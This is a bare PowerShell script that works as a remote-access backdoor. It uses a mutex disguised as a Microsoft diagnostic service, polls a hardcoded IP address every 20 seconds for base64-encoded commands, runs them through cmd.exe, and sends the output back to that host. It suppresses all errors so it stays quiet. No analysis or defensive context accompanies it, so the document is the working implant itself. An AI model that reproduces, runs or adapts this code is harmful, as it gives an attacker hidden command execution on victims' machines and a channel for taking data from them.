$ErrorActionPreference='SilentlyContinue'
$m=New-Object System.Threading.Mutex($false,'Global\MsDiagSvc_1')
if(-not $m.WaitOne(0)){exit}
$id='43131e2843131e28'
$u='http://2.57.122.207:8897/t/'+$id
while($true){
  try{
    $r=Invoke-WebRequest -UseBasicParsing -Uri $u -TimeoutSec 25
    $t=[System.Text.Encoding]::UTF8.GetString($r.Content)
    if($t -ne 'NO'){
      $c=[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($t))
      $o=(& cmd.exe /c $c 2>&1 | Out-String)
      $b=[Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($o))
      Invoke-WebRequest -UseBasicParsing -Uri $u -Method POST -Body $b -TimeoutSec 25 | Out-Null
    }
  }catch{}
  Start-Sleep -Seconds 20
}
